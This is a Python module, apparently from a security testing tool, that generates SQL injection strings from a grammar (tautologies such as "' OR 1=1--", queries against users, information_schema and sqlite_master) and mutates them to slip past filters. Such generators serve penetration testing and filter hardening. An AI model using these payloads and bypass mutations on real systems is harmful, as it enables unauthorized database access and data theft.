"""
Grammar-Based Mutation Engine (LR(1)).

Instead of static strings, this engine generates syntactically valid 
but complex SQL/XSS structures starting from a grammar.

Author: V-8 Security Research Team
"""

import random
import logging
from typing import List, Dict, Union

logger = logging.getLogger(__name__)

class GrammarEngine:
    """
    Core engine for generating logical mutations from grammars.
    """
    
    # SQL Subset Grammar
    SQL_GRAMMAR = {
        "SELECT": [
            "SELECT {COLUMNS} FROM {TABLE} WHERE {CONDITION}",
            "SELECT {COLUMNS} FROM {TABLE} GROUP BY {COLUMNS} HAVING {CONDITION}",
            "SELECT {COLUMNS} FROM {TABLE} {JOIN} WHERE {CONDITION}"
        ],
        "COLUMNS": ["*", "id", "username", "password", "email", "1,2,3,4,5"],
        "TABLE": ["users", "accounts", "information_schema.tables", "sqlite_master"],
        "CONDITION": [
            "{COL}='{VAL}'",
            "{COL} LIKE '%{VAL}%'",
            "1={ONE}",
            "EXISTS(SELECT 1 FROM {TABLE} WHERE {COL}='{VAL}')"
        ],
        "JOIN": ["JOIN {TABLE} ON 1=1", "LEFT JOIN {TABLE} ON {COL}={COL}"],
        "VAL": ["admin", "root", "' OR 1=1--", "1"],
        "ONE": ["1", "(SELECT 1)", "CASE WHEN 1=1 THEN 1 ELSE 0 END"],
        "COL": ["id", "name"]
    }

    def __init__(self, grammar: Dict = None):
        self.grammar = grammar or self.SQL_GRAMMAR

    def generate(self, symbol: str = "SELECT", depth: int = 0, max_depth: int = 5) -> str:
        """Recursively generate from grammar."""
        if depth >= max_depth:
            # Fallback to a terminal or simple value if too deep
            return "1"

        if symbol not in self.grammar:
            return symbol

        pattern = random.choice(self.grammar[symbol])
        
        # Find placeholders like {SYMBOL}
        import re
        placeholders = re.findall(r'\{([A-Z_]+)\}', pattern)
        
        result = pattern
        for p in placeholders:
            generated = self.generate(p, depth + 1, max_depth)
            result = result.replace(f"{{{p}}}", generated, 1)
            
        return result

    def generate_sqli_bypass(self, base_payload: str) -> List[str]:
        """Apply grammar-based mutation to an SQLi payload."""
        mutations = []
        # Logical equivalence mutations
        equivalences = [
            lambda p: p.replace("1=1", "(SELECT 1)=1"),
            lambda p: p.replace("1=1", "67=67"),
            lambda p: p.replace("--", "/*" + " " * random.randint(1,10) + "*/--"),
            lambda p: p.replace("OR", "||"),
            lambda p: p.replace("AND", "&&"),
        ]
        
        for _ in range(5):
            current = base_payload
            for eq in random.sample(equivalences, 2):
                current = eq(current)
            mutations.append(current)
            
        return mutations

__all__ = ['GrammarEngine']
